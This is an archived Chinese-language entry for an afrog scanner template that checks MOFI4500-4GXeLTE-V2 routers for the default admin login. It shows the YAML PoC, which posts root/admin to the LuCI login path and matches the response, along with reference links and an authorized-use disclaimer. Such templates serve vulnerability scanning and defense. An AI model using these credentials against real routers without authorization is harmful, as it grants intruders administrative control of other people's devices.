---
title: 'mofi4500-default-password: MOFI4500-4GXeLTE-V2 Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: MOFI4500
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/mofi4500-default-password.yaml
biupoc_url: https://poc.biu.life/ti/NJcUrhIGZIFGvdfp5ohvliODqpANtk2Q3dujsNFGNRT7RZaqr_Nn2s4fs9x2ca7xpLNmkYSFF2H6k5ihOjA6tMMHVCs7BzS7J3GP7YQ
references:
- https://router-network.com/mofi-network/mofi4500-4gxelte
- https://portforward.com/mofi-network/passwords/
- https://oliveip.freshdesk.com/support/solutions/articles/48000974175-mofi4500-4gxelte-v2-wifi-setup
- https://mofinetwork-firmware.s3.dualstack.us-east-1.amazonaws.com/MOFI4500_V3/MOFI4500_V2_V3_USER_MANUAL.pdf
- https://modem.tools/router/mofi-network/mofi4500-4gxelte-v2
- https://kpevo.zendesk.com/hc/en-us/articles/5702216454295-MOFI-4500-SSID-Password-Change
- https://www.hardreset.info/devices/mofi-network/mofi-network-mofi4500-4gxelte-v2/faq/setup-router/setup-router/
- https://router-network.com/mofi-network-router-login
---

# mofi4500-default-password: MOFI4500-4GXeLTE-V2 Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NJcUrhIGZIFGvdfp5ohvliODqpANtk2Q3dujsNFGNRT7RZaqr_Nn2s4fs9x2ca7xpLNmkYSFF2H6k5ihOjA6tMMHVCs7BzS7J3GP7YQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：MOFI4500
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

MOFI4500-4GXeLTE-V2 default admin login credentials were detected.

## PoC

```yaml
id: mofi4500-default-password

info:
  name: MOFI4500-4GXeLTE-V2 Default Login
  author: pikpikcu
  severity: critical
  verified: false
  description: |-
    MOFI4500-4GXeLTE-V2 default admin login credentials were detected.
  reference:
    - https://www.tenable.com/plugins/nessus/105245
  tags: default-login,mofi4500,4gxe-lte-v2
  created: 2023/06/24

rules:
  r0:
    request:
      method: POST
      path: /cgi-bin/luci/
      body: username=root&password=admin
    expression: response.status == 200 && response.body.bcontains(b'MOFI4500 - General - LuCI')
expression: r0()
```

独立文件：[`pocs/2025/2025_mofi4500-default-password-mofi4500-4gxelte-v2-default-login.yaml`](../../pocs/2025/2025_mofi4500-default-password-mofi4500-4gxelte-v2-default-login.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/mofi4500-default-password.yaml
- https://router-network.com/mofi-network/mofi4500-4gxelte
- https://portforward.com/mofi-network/passwords/
- https://oliveip.freshdesk.com/support/solutions/articles/48000974175-mofi4500-4gxelte-v2-wifi-setup
- https://mofinetwork-firmware.s3.dualstack.us-east-1.amazonaws.com/MOFI4500_V3/MOFI4500_V2_V3_USER_MANUAL.pdf
- https://modem.tools/router/mofi-network/mofi4500-4gxelte-v2
- https://kpevo.zendesk.com/hc/en-us/articles/5702216454295-MOFI-4500-SSID-Password-Change
- https://www.hardreset.info/devices/mofi-network/mofi-network-mofi4500-4gxelte-v2/faq/setup-router/setup-router/
- https://router-network.com/mofi-network-router-login
